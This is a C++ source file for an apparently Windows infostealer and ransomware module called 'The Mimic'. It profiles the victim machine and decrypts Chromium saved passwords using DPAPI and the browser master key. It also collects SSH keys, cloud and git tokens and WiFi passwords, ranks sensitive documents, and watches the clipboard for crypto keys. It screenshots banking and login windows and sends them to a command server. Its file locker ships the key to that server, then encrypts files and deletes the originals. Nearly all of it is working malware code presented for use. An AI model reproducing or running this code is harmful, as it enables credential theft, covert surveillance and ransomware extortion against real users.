/*
 * The Mimic — Brain (C++ native)
 * Autonomous target assessment, credential harvesting,
 * document scoring, clipboard ops, screen capture, file locker.
 */

#include "mimic.h"
#include <algorithm>
#include <fstream>
#include <sstream>
#include <regex>

namespace Brain {

// ============================================================
// TARGET PROFILER
// ============================================================

struct SignalSet {
    std::vector<std::string> apps;
    std::vector<std::string> dirs;
    std::vector<std::string> exts;
};

static std::map<std::string, SignalSet> g_signals = {
    { "developer", {
        {"code.exe","devenv.exe","idea64.exe","pycharm64.exe","node.exe","git.exe","docker.exe","wsl.exe"},
        {".git",".ssh",".npm",".cargo","node_modules",".vscode",".idea",".docker"},
        {".py",".js",".ts",".go",".rs",".java"}
    }},
    { "corporate", {
        {"outlook.exe","teams.exe","slack.exe","zoom.exe","onedrive.exe","winword.exe","excel.exe","powerpnt.exe"},
        {"OneDrive","SharePoint"},
        {".docx",".pptx",".xlsx",".msg",".eml"}
    }},
    { "finance", {
        {"quickbooks.exe","sage.exe"},
        {"QuickBooks","Financial","Tax Returns"},
        {".qbw",".qbb"}
    }},
    { "sysadmin", {
        {"mmc.exe","putty.exe","winscp.exe","mremoteng.exe","securecrt.exe","mobaxterm.exe"},
        {".kube",".aws",".azure","terraform"},
        {".rdp",".ppk",".ovpn",".tf",".tfstate"}
    }},
    { "personal", {
        {"steam.exe","epicgameslauncher.exe","discord.exe","spotify.exe"},
        {"Steam","Epic Games"},
        {".mp3",".mp4",".mkv"}
    }},
};

static std::map<std::string, double> g_scores;

static void ScanRunningApps() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;

    PROCESSENTRY32W pe = { sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            std::wstring wname(pe.szExeFile);
            std::string name(wname.begin(), wname.end());
            for (auto& c : name) c = (char)tolower(c);

            for (auto& [mtype, sigs] : g_signals) {
                for (auto& app : sigs.apps) {
                    if (name == app) g_scores[mtype] += 3.0;
                }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static void ScanInstalledSoftware() {
    const wchar_t* paths[] = {
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
        L"SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Uninstall",
    };

    for (auto& regpath : paths) {
        HKEY key;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, regpath, 0, KEY_READ, &key) != ERROR_SUCCESS)
            continue;

        DWORD subkeys = 0;
        RegQueryInfoKeyW(key, NULL, NULL, NULL, &subkeys, NULL, NULL, NULL, NULL, NULL, NULL, NULL);

        for (DWORD i = 0; i < subkeys; i++) {
            wchar_t subname[256];
            DWORD snlen = 256;
            if (RegEnumKeyExW(key, i, subname, &snlen, NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
                continue;

            HKEY sub;
            if (RegOpenKeyExW(key, subname, 0, KEY_READ, &sub) == ERROR_SUCCESS) {
                wchar_t displayname[512];
                DWORD dnlen = sizeof(displayname);
                if (RegQueryValueExW(sub, L"DisplayName", NULL, NULL,
                                     (BYTE*)displayname, &dnlen) == ERROR_SUCCESS) {
                    std::wstring wdn(displayname);
                    std::string dn(wdn.begin(), wdn.end());
                    for (auto& c : dn) c = (char)tolower(c);

                    if (dn.find("visual studio") != std::string::npos ||
                        dn.find("python") != std::string::npos ||
                        dn.find("node") != std::string::npos)
                        g_scores["developer"] += 1.0;
                    if (dn.find("office") != std::string::npos ||
                        dn.find("teams") != std::string::npos)
                        g_scores["corporate"] += 1.0;
                    if (dn.find("quickbooks") != std::string::npos)
                        g_scores["finance"] += 2.0;
                    if (dn.find("putty") != std::string::npos ||
                        dn.find("vmware") != std::string::npos)
                        g_scores["sysadmin"] += 1.0;
                }
                RegCloseKey(sub);
            }
        }
        RegCloseKey(key);
    }
}

static bool CheckDomainJoined() {
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;

    HANDLE rd, wr;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    CreatePipe(&rd, &wr, &sa, 0);
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
    si.hStdOutput = wr; si.hStdError = wr;

    wchar_t cmd[] = L"systeminfo";
    if (!CreateProcessW(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(rd); CloseHandle(wr); return false;
    }
    CloseHandle(wr);

    std::string output;
    char buf[4096]; DWORD br;
    while (ReadFile(rd, buf, sizeof(buf), &br, NULL) && br)
        output.append(buf, br);
    CloseHandle(rd);
    WaitForSingleObject(pi.hProcess, 10000);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);

    if (output.find("Domain:") != std::string::npos &&
        output.find("WORKGROUP") == std::string::npos) {
        g_scores["corporate"] += 5.0;
        return true;
    }
    return false;
}

Assessment Assess() {
    g_scores.clear();
    ScanRunningApps();
    ScanInstalledSoftware();
    bool domain = CheckDomainJoined();

    // Normalize
    double total = 0;
    for (auto& [k, v] : g_scores) total += v;
    if (total == 0) total = 1;

    Assessment a;
    double best = 0;
    for (auto& [k, v] : g_scores) {
        double norm = v / total;
        a.scores[k] = norm;
        if (norm > best) {
            best = norm;
            a.confidence = norm;
            if (k == "developer")  a.type = MachineType::Developer;
            else if (k == "corporate") a.type = MachineType::Corporate;
            else if (k == "finance")   a.type = MachineType::Finance;
            else if (k == "sysadmin")  a.type = MachineType::Sysadmin;
            else if (k == "personal")  a.type = MachineType::Personal;
        }
    }
    a.domain_joined = domain;

    char hostname[256], username[256];
    DWORD hlen = 256, ulen = 256;
    GetComputerNameA(hostname, &hlen);
    GetEnvironmentVariableA("USERNAME", username, 256);
    a.hostname = hostname;
    a.username = username;

    return a;
}

// ============================================================
// CREDENTIAL HARVESTING
// ============================================================

// DPAPI decrypt
static std::vector<uint8_t> DPAPIDecrypt(const uint8_t* data, size_t len) {
    DATA_BLOB in = { (DWORD)len, (BYTE*)data };
    DATA_BLOB out = {};
    if (CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) {
        std::vector<uint8_t> result(out.pbData, out.pbData + out.cbData);
        LocalFree(out.pbData);
        return result;
    }
    return {};
}

// Chromium master key extraction
static std::vector<uint8_t> GetChromiumMasterKey(const std::string& localStatePath) {
    std::ifstream f(localStatePath);
    if (!f.is_open()) return {};
    std::string content((std::istreambuf_iterator<char>(f)), {});
    f.close();

    // Find "encrypted_key":"BASE64..."
    size_t pos = content.find("\"encrypted_key\":\"");
    if (pos == std::string::npos) return {};
    pos += 17;
    size_t end = content.find("\"", pos);
    if (end == std::string::npos) return {};

    std::string b64key = content.substr(pos, end - pos);

    // Base64 decode
    DWORD decoded_len = 0;
    CryptStringToBinaryA(b64key.c_str(), (DWORD)b64key.size(),
                          CRYPT_STRING_BASE64, NULL, &decoded_len, NULL, NULL);
    std::vector<uint8_t> decoded(decoded_len);
    CryptStringToBinaryA(b64key.c_str(), (DWORD)b64key.size(),
                          CRYPT_STRING_BASE64, decoded.data(), &decoded_len, NULL, NULL);

    // Remove "DPAPI" prefix (5 bytes)
    if (decoded.size() > 5) {
        return DPAPIDecrypt(decoded.data() + 5, decoded.size() - 5);
    }
    return {};
}

// AES-GCM decrypt (Chromium v10/v11 values)
static std::string DecryptChromiumValue(const uint8_t* enc, size_t enc_len,
                                         const std::vector<uint8_t>& masterKey) {
    if (enc_len < 15 || masterKey.empty()) return "";

    // Check v10/v11 prefix
    // Chromium uses v10 or v11 prefix (3 bytes: 'v','1','0' or 'v','1','1')
    if (enc_len < 3 || enc[0] != 'v' || enc[1] != '1' || (enc[2] != '0' && enc[2] != '1')) {
        // Old DPAPI
        auto dec = DPAPIDecrypt(enc, enc_len);
        return std::string(dec.begin(), dec.end());
    }

    const uint8_t* nonce = enc + 3;       // 12 bytes
    const uint8_t* ciphertext = enc + 15;
    size_t ct_len = enc_len - 15;

    // BCrypt AES-GCM
    BCRYPT_ALG_HANDLE alg;
    BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0);
    BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                      (BYTE*)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);

    BCRYPT_KEY_HANDLE hkey;
    BCryptGenerateSymmetricKey(alg, &hkey, NULL, 0,
                                (BYTE*)masterKey.data(), (ULONG)masterKey.size(), 0);

    // GCM tag is last 16 bytes of ciphertext
    if (ct_len < 16) { BCryptDestroyKey(hkey); BCryptCloseAlgorithmProvider(alg, 0); return ""; }
    size_t payload_len = ct_len - 16;
    const uint8_t* tag = ciphertext + payload_len;

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = (BYTE*)nonce;
    authInfo.cbNonce = 12;
    authInfo.pbTag = (BYTE*)tag;
    authInfo.cbTag = 16;

    std::vector<uint8_t> plaintext(payload_len);
    ULONG pt_len = 0;
    NTSTATUS st = BCryptDecrypt(hkey, (BYTE*)ciphertext, (ULONG)payload_len,
                                 &authInfo, NULL, 0,
                                 plaintext.data(), (ULONG)plaintext.size(), &pt_len, 0);

    BCryptDestroyKey(hkey);
    BCryptCloseAlgorithmProvider(alg, 0);

    if (NT_SUCCESS(st))
        return std::string(plaintext.begin(), plaintext.begin() + pt_len);
    return "";
}

// Harvest all credential types
std::vector<LootItem> HarvestCredentials() {
    std::vector<LootItem> findings;
    char localappdata[MAX_PATH], appdata[MAX_PATH], userprofile[MAX_PATH];
    GetEnvironmentVariableA("LOCALAPPDATA", localappdata, MAX_PATH);
    GetEnvironmentVariableA("APPDATA", appdata, MAX_PATH);
    GetEnvironmentVariableA("USERPROFILE", userprofile, MAX_PATH);

    // --- Chromium browsers ---
    struct { const char* name; std::string base; } browsers[] = {
        { "chrome", std::string(localappdata) + "\\Google\\Chrome\\User Data" },
        { "edge",   std::string(localappdata) + "\\Microsoft\\Edge\\User Data" },
        { "brave",  std::string(localappdata) + "\\BraveSoftware\\Brave-Browser\\User Data" },
    };

    for (auto& browser : browsers) {
        DWORD attr = GetFileAttributesA(browser.base.c_str());
        if (attr == INVALID_FILE_ATTRIBUTES) continue;

        auto masterKey = GetChromiumMasterKey(browser.base + "\\Local State");

        // NOTE: Full SQLite parsing requires embedded sqlite3 amalgamation.
        // For the native build, we copy the DB and use the Windows sqlite3
        // shell or embed sqlite3.c. For now, store the raw DB for server-side parsing.
        const char* profiles[] = { "Default", "Profile 1", "Profile 2" };
        for (auto& profile : profiles) {
            std::string loginDb = browser.base + "\\" + profile + "\\Login Data";
            DWORD a2 = GetFileAttributesA(loginDb.c_str());
            if (a2 == INVALID_FILE_ATTRIBUTES) continue;

            // Copy DB to temp
            char tmp[MAX_PATH];
            GetTempPathA(MAX_PATH, tmp);
            std::string tmpDb = std::string(tmp) + browser.name + std::string("_login.db");
            CopyFileA(loginDb.c_str(), tmpDb.c_str(), FALSE);

            // Read raw DB bytes for server-side processing
            HANDLE hf = CreateFileA(tmpDb.c_str(), GENERIC_READ, FILE_SHARE_READ,
                                     NULL, OPEN_EXISTING, 0, NULL);
            if (hf != INVALID_HANDLE_VALUE) {
                DWORD sz = GetFileSize(hf, NULL);
                if (sz > 0 && sz < 10*1024*1024) {
                    std::vector<uint8_t> db(sz);
                    DWORD br;
                    ReadFile(hf, db.data(), sz, &br, NULL);
                    findings.push_back({
                        "browser_db", browser.name, profile,
                        "", db
                    });
                }
                CloseHandle(hf);
            }
            DeleteFileA(tmpDb.c_str());

            // Also grab master key for server-side decryption
            if (!masterKey.empty()) {
                findings.push_back({
                    "chromium_master_key", browser.name, "",
                    "", masterKey
                });
            }
        }
    }

    // --- SSH Keys ---
    std::string sshDir = std::string(userprofile) + "\\.ssh";
    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA((sshDir + "\\*").c_str(), &fd);
    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            std::string name = fd.cFileName;
            if (name == "known_hosts" || name == "config" || name == "authorized_keys")
                continue;

            std::string path = sshDir + "\\" + name;
            std::ifstream f(path, std::ios::binary);
            if (f.is_open()) {
                std::string content((std::istreambuf_iterator<char>(f)), {});
                f.close();
                if (content.find("PRIVATE KEY") != std::string::npos) {
                    findings.push_back({
                        "ssh_key", path, name, content, {}
                    });
                }
            }
        } while (FindNextFileA(hFind, &fd));
        FindClose(hFind);
    }

    // --- Cloud tokens ---
    struct { const char* name; std::string path; } tokens[] = {
        { "aws_creds",    std::string(userprofile) + "\\.aws\\credentials" },
        { "aws_config",   std::string(userprofile) + "\\.aws\\config" },
        { "kube_config",  std::string(userprofile) + "\\.kube\\config" },
        { "docker_config", std::string(userprofile) + "\\.docker\\config.json" },
        { "npm_token",    std::string(userprofile) + "\\.npmrc" },
        { "git_creds",    std::string(userprofile) + "\\.git-credentials" },
    };
    for (auto& t : tokens) {
        std::ifstream f(t.path);
        if (f.is_open()) {
            std::string content((std::istreambuf_iterator<char>(f)), {});
            f.close();
            if (!content.empty()) {
                findings.push_back({
                    "cloud_token", t.name, t.path, content, {}
                });
            }
        }
    }

    // --- WiFi passwords ---
    {
        STARTUPINFOW si = { sizeof(si) };
        PROCESS_INFORMATION pi = {};
        si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
        si.wShowWindow = SW_HIDE;
        HANDLE rd, wr;
        SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
        CreatePipe(&rd, &wr, &sa, 0);
        SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
        si.hStdOutput = wr;
        wchar_t cmd[] = L"netsh wlan show profiles";
        if (CreateProcessW(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            CloseHandle(wr);
            std::string output;
            char buf[4096]; DWORD br;
            while (ReadFile(rd, buf, sizeof(buf), &br, NULL) && br)
                output.append(buf, br);
            CloseHandle(rd);
            WaitForSingleObject(pi.hProcess, 10000);
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);

            // Parse SSIDs and get passwords
            std::istringstream iss(output);
            std::string line;
            while (std::getline(iss, line)) {
                size_t pos = line.find("All User Profile");
                if (pos == std::string::npos) continue;
                pos = line.find(":", pos);
                if (pos == std::string::npos) continue;
                std::string ssid = line.substr(pos + 2);
                while (!ssid.empty() && (ssid.back() == '\r' || ssid.back() == ' '))
                    ssid.pop_back();
                if (ssid.empty()) continue;

                // Get password
                std::wstring wcmd2 = L"netsh wlan show profile \"" +
                    std::wstring(ssid.begin(), ssid.end()) + L"\" key=clear";
                std::vector<wchar_t> cbuf(wcmd2.begin(), wcmd2.end());
                cbuf.push_back(0);

                STARTUPINFOW si2 = { sizeof(si2) };
                PROCESS_INFORMATION pi2 = {};
                si2.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
                si2.wShowWindow = SW_HIDE;
                HANDLE rd2, wr2;
                CreatePipe(&rd2, &wr2, &sa, 0);
                SetHandleInformation(rd2, HANDLE_FLAG_INHERIT, 0);
                si2.hStdOutput = wr2;
                if (CreateProcessW(NULL, cbuf.data(), NULL, NULL, TRUE,
                                   CREATE_NO_WINDOW, NULL, NULL, &si2, &pi2)) {
                    CloseHandle(wr2);
                    std::string out2;
                    while (ReadFile(rd2, buf, sizeof(buf), &br, NULL) && br)
                        out2.append(buf, br);
                    CloseHandle(rd2);
                    WaitForSingleObject(pi2.hProcess, 5000);
                    CloseHandle(pi2.hProcess); CloseHandle(pi2.hThread);

                    size_t kpos = out2.find("Key Content");
                    if (kpos != std::string::npos) {
                        kpos = out2.find(":", kpos);
                        if (kpos != std::string::npos) {
                            std::string pw = out2.substr(kpos + 2);
                            while (!pw.empty() && (pw.back() == '\r' || pw.back() == '\n' || pw.back() == ' '))
                                pw.pop_back();
                            findings.push_back({
                                "wifi", ssid, "", pw, {}
                            });
                        }
                    }
                } else {
                    CloseHandle(rd2); CloseHandle(wr2);
                }
            }
        } else {
            CloseHandle(rd); CloseHandle(wr);
        }
    }

    return findings;
}

// ============================================================
// DOCUMENT SCORING
// ============================================================

struct KeywordWeight { const char* kw; double weight; };
static KeywordWeight g_keywords[] = {
    {"account number",10},{"routing number",10},{"bank",5},{"wire transfer",10},
    {"credit card",10},{"social security",10},{"ssn",10},{"tax return",9},
    {"confidential",7},{"proprietary",7},{"trade secret",10},{"nda",8},
    {"merger",9},{"salary",7},{"password",10},{"private key",10},{"api key",10},
    {"access token",10},{"seed phrase",10},{"mnemonic",10},{"wallet",7},
    {nullptr,0}
};

static double ScoreFile(const std::string& path, const std::string& name, DWORD size, FILETIME ftWrite) {
    double score = 0;
    std::string lower = name;
    for (auto& c : lower) c = (char)tolower(c);

    // Extension
    std::string ext;
    size_t dot = lower.rfind('.');
    if (dot != std::string::npos) ext = lower.substr(dot);

    struct { const char* e; double w; } exts[] = {
        {".docx",3},{".xlsx",4},{".pdf",3},{".csv",3},{".pst",8},{".ost",8},
        {".kdbx",10},{".rdp",5},{".ppk",8},{".pem",8},{".key",8},{".pfx",8},
        {".ovpn",6},{".wallet",10},{nullptr,0}
    };
    for (int i = 0; exts[i].e; i++)
        if (ext == exts[i].e) { score += exts[i].w; break; }

    // Filename keywords
    for (int i = 0; g_keywords[i].kw; i++)
        if (lower.find(g_keywords[i].kw) != std::string::npos)
            score += g_keywords[i].weight;

    // Recency
    FILETIME now;
    GetSystemTimeAsFileTime(&now);
    ULARGE_INTEGER uNow, uWrite;
    uNow.LowPart = now.dwLowDateTime; uNow.HighPart = now.dwHighDateTime;
    uWrite.LowPart = ftWrite.dwLowDateTime; uWrite.HighPart = ftWrite.dwHighDateTime;
    double days = (double)(uNow.QuadPart - uWrite.QuadPart) / (10000000.0 * 86400.0);
    if (days < 7) score *= 2.0;
    else if (days < 30) score *= 1.5;

    // Size penalty
    if (size > 50000000) score *= 0.3;
    else if (size > 10000000) score *= 0.6;

    return score;
}

std::vector<std::pair<double, std::string>> ScoreDocuments(int max_files) {
    std::vector<std::pair<double, std::string>> results;

    char userprofile[MAX_PATH];
    GetEnvironmentVariableA("USERPROFILE", userprofile, MAX_PATH);

    std::string roots[] = {
        std::string(userprofile) + "\\Documents",
        std::string(userprofile) + "\\Desktop",
        std::string(userprofile) + "\\Downloads",
    };

    int count = 0;
    for (auto& root : roots) {
        // Simple recursive scan using FindFirstFile
        std::vector<std::string> dirs = { root };
        while (!dirs.empty() && count < max_files) {
            std::string dir = dirs.back();
            dirs.pop_back();

            WIN32_FIND_DATAA fd;
            HANDLE hFind = FindFirstFileA((dir + "\\*").c_str(), &fd);
            if (hFind == INVALID_HANDLE_VALUE) continue;
            do {
                std::string name = fd.cFileName;
                if (name == "." || name == "..") continue;
                std::string full = dir + "\\" + name;

                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    dirs.push_back(full);
                } else {
                    double s = ScoreFile(full, name, fd.nFileSizeLow, fd.ftLastWriteTime);
                    if (s > 0) results.push_back({ s, full });
                    count++;
                }
            } while (FindNextFileA(hFind, &fd) && count < max_files);
            FindClose(hFind);
        }
    }

    std::sort(results.begin(), results.end(),
              [](auto& a, auto& b) { return a.first > b.first; });
    if (results.size() > 200) results.resize(200);
    return results;
}

// ============================================================
// CLIPBOARD MONITOR
// ============================================================

static std::atomic<bool> g_clip_running{false};
static std::thread g_clip_thread;
static std::vector<LootItem> g_clip_captured;
static std::mutex g_clip_lock;

static void ClipboardLoop() {
    std::string last;
    while (g_clip_running) {
        if (OpenClipboard(NULL)) {
            HANDLE h = GetClipboardData(CF_UNICODETEXT);
            if (h) {
                wchar_t* wdata = (wchar_t*)GlobalLock(h);
                if (wdata) {
                    std::wstring ws(wdata);
                    std::string text(ws.begin(), ws.end());
                    GlobalUnlock(h);

                    if (!text.empty() && text != last) {
                        last = text;
                        // Check for interesting patterns
                        // BTC: starts with 1,3, or bc1
                        // ETH: starts with 0x, 42 chars
                        // 64-char hex: private key
                        bool interesting = false;
                        if ((text[0] == '1' || text[0] == '3') && text.size() >= 26 && text.size() <= 35)
                            interesting = true;
                        if (text.substr(0, 3) == "bc1" && text.size() >= 42)
                            interesting = true;
                        if (text.substr(0, 2) == "0x" && text.size() == 42)
                            interesting = true;
                        if (text.size() == 64) {
                            bool allhex = true;
                            for (char c : text)
                                if (!isxdigit(c)) { allhex = false; break; }
                            if (allhex) interesting = true;
                        }

                        if (interesting) {
                            std::lock_guard<std::mutex> lk(g_clip_lock);
                            g_clip_captured.push_back({
                                "clipboard", "", "", text, {}
                            });
                        }
                    }
                }
            }
            CloseClipboard();
        }
        Sleep(500);
    }
}

void StartClipboardMonitor() {
    g_clip_running = true;
    g_clip_thread = std::thread(ClipboardLoop);
}

// ============================================================
// SCREEN CAPTURE
// ============================================================

static std::atomic<bool> g_screen_running{false};
static std::thread g_screen_thread;

static const char* INTERESTING[] = {
    "log in","login","sign in","password","bank","chase","paypal",
    "coinbase","binance","1password","keepass","lastpass","outlook",
    "gmail","admin","dashboard","vpn",nullptr
};

static bool ShouldCapture(const std::string& title) {
    std::string lower = title;
    for (auto& c : lower) c = (char)tolower(c);
    for (int i = 0; INTERESTING[i]; i++)
        if (lower.find(INTERESTING[i]) != std::string::npos) return true;
    return false;
}

static std::vector<uint8_t> CaptureScreen() {
    int w = GetSystemMetrics(SM_CXSCREEN);
    int h = GetSystemMetrics(SM_CYSCREEN);
    HDC hdc = GetDC(NULL);
    HDC mem = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc, w, h);
    SelectObject(mem, bmp);
    BitBlt(mem, 0, 0, w, h, hdc, 0, 0, SRCCOPY);

    BITMAPINFOHEADER bi = {};
    bi.biSize = sizeof(bi);
    bi.biWidth = w;
    bi.biHeight = -h;
    bi.biPlanes = 1;
    bi.biBitCount = 24;
    int stride = ((w * 3 + 3) & ~3);
    int img_size = stride * h;

    std::vector<uint8_t> pixels(img_size);
    GetDIBits(mem, bmp, 0, h, pixels.data(), (BITMAPINFO*)&bi, DIB_RGB_COLORS);

    DeleteObject(bmp);
    DeleteDC(mem);
    ReleaseDC(NULL, hdc);

    // Build BMP file
    std::vector<uint8_t> file;
    file.push_back('B'); file.push_back('M');
    DWORD fsize = 54 + img_size;
    file.insert(file.end(), (uint8_t*)&fsize, (uint8_t*)&fsize + 4);
    file.push_back(0); file.push_back(0); file.push_back(0); file.push_back(0);
    DWORD offset = 54;
    file.insert(file.end(), (uint8_t*)&offset, (uint8_t*)&offset + 4);
    file.insert(file.end(), (uint8_t*)&bi, (uint8_t*)&bi + sizeof(bi));
    file.insert(file.end(), pixels.begin(), pixels.end());

    return file;
}

static void ScreenLoop(const BehaviorProfile* prof) {
    while (g_screen_running) {
        if (prof && !Profiler::IsNormalWindow(prof)) {
            Sleep(10000); continue;
        }

        HWND hwnd = GetForegroundWindow();
        int len = GetWindowTextLengthA(hwnd);
        if (len > 0) {
            std::string title(len + 1, 0);
            GetWindowTextA(hwnd, &title[0], len + 1);
            title.resize(len);

            if (ShouldCapture(title)) {
                auto img = CaptureScreen();
                if (!img.empty()) {
                    C2::QueueExfil(img, 5);
                }
            }
        }
        Sleep(10000);
    }
}

void StartScreenCapture(const BehaviorProfile* prof) {
    g_screen_running = true;
    g_screen_thread = std::thread(ScreenLoop, prof);
}

void StopMonitors() {
    g_clip_running = false;
    g_screen_running = false;
    if (g_clip_thread.joinable()) g_clip_thread.join();
    if (g_screen_thread.joinable()) g_screen_thread.join();
}

// ============================================================
// FILE LOCKER
// ============================================================

static uint8_t g_locker_key[32] = {};
static uint8_t g_locker_iv[16] = {};
static bool g_locker_armed = false;

static void GenerateLockerKey() {
    BCryptGenRandom(NULL, g_locker_key, 32, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    BCryptGenRandom(NULL, g_locker_iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
}

bool ActivateLocker(const std::vector<uint8_t>& passphrase) {
    // Hash passphrase
    BCRYPT_ALG_HANDLE alg;
    BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
    uint8_t hash[32];
    BCryptHash(alg, NULL, 0, (BYTE*)passphrase.data(), (ULONG)passphrase.size(), hash, 32);
    BCryptCloseAlgorithmProvider(alg, 0);

    // Check first 16 hex chars
    char hex[17];
    for (int i = 0; i < 8; i++) sprintf_s(hex + i * 2, 3, "%02x", hash[i]);
    hex[16] = 0;

    if (strcmp(hex, Config::ACTIVATION_HASH) != 0) return false;

    // Generate key
    GenerateLockerKey();

    // Exfil key to C2 (priority 0)
    std::string keyBundle = "{\"type\":\"locker_key\",\"key\":\"";
    // Base64 encode key
    DWORD b64len = 0;
    CryptBinaryToStringA(g_locker_key, 32, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                          NULL, &b64len);
    std::string b64key(b64len, 0);
    CryptBinaryToStringA(g_locker_key, 32, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                          &b64key[0], &b64len);
    keyBundle += b64key + "\",\"iv\":\"";
    CryptBinaryToStringA(g_locker_iv, 16, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                          NULL, &b64len);
    std::string b64iv(b64len, 0);
    CryptBinaryToStringA(g_locker_iv, 16, CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF,
                          &b64iv[0], &b64len);
    keyBundle += b64iv + "\"}";

    std::vector<uint8_t> kb(keyBundle.begin(), keyBundle.end());
    C2::QueueExfil(kb, 0);
    int sent = C2::FlushExfil(1);

    if (sent > 0) {
        g_locker_armed = true;

        // Backup: XOR-wrap key with passphrase hash, store in ADS
        uint8_t backup[48];
        memcpy(backup, g_locker_key, 32);
        memcpy(backup + 32, g_locker_iv, 16);
        for (int i = 0; i < 48; i++) backup[i] ^= hash[i % 32];

        std::string host = Ghost::FindADSHost();
        Ghost::WriteADS(host, Config::STREAM_BACKUP, backup, 48);
    }
    return g_locker_armed;
}

static bool LockSingleFile(const std::string& filepath) {
    if (!g_locker_armed) return false;

    // Read file
    HANDLE hf = CreateFileA(filepath.c_str(), GENERIC_READ, 0, NULL,
                             OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return false;
    DWORD sz = GetFileSize(hf, NULL);
    if (sz == 0 || sz > 100 * 1024 * 1024) { CloseHandle(hf); return false; }
    std::vector<uint8_t> plain(sz);
    DWORD br;
    ReadFile(hf, plain.data(), sz, &br, NULL);
    CloseHandle(hf);

    // Generate unique IV per file
    uint8_t file_iv[16];
    BCryptGenRandom(NULL, file_iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    // AES-256-CBC encrypt via BCrypt
    BCRYPT_ALG_HANDLE alg;
    BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0);
    BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                      (BYTE*)BCRYPT_CHAIN_MODE_CBC,
                      sizeof(BCRYPT_CHAIN_MODE_CBC), 0);

    BCRYPT_KEY_HANDLE hkey;
    BCryptGenerateSymmetricKey(alg, &hkey, NULL, 0, g_locker_key, 32, 0);

    // PKCS7 padding
    int pad = 16 - (sz % 16);
    plain.resize(sz + pad, (uint8_t)pad);

    ULONG ct_len = 0;
    uint8_t iv_copy[16];
    memcpy(iv_copy, file_iv, 16);
    BCryptEncrypt(hkey, plain.data(), (ULONG)plain.size(), NULL,
                  iv_copy, 16, NULL, 0, &ct_len, 0);

    std::vector<uint8_t> cipher(ct_len);
    memcpy(iv_copy, file_iv, 16);
    BCryptEncrypt(hkey, plain.data(), (ULONG)plain.size(), NULL,
                  iv_copy, 16, cipher.data(), ct_len, &ct_len, 0);

    BCryptDestroyKey(hkey);
    BCryptCloseAlgorithmProvider(alg, 0);

    // Write encrypted file: [IV(16)] [ciphertext]
    // Prepend IV so decryption knows which IV was used
    std::string outpath = filepath + ".locked";
    HANDLE hout = CreateFileA(outpath.c_str(), GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hout == INVALID_HANDLE_VALUE) return false;
    DWORD bw;
    WriteFile(hout, file_iv, 16, &bw, NULL);        // IV first
    WriteFile(hout, cipher.data(), ct_len, &bw, NULL); // Then ciphertext
    CloseHandle(hout);

    // Delete original
    DeleteFileA(filepath.c_str());
    return true;
}

int LockFiles(const std::vector<std::pair<double, std::string>>& targets) {
    if (!g_locker_armed) return 0;
    int count = 0;
    int limit = (int)std::min((size_t)100, targets.size());
    for (int i = 0; i < limit; i++) {
        if (LockSingleFile(targets[i].second)) count++;
        Sleep(100);  // Pace
    }
    return count;
}

} // namespace Brain
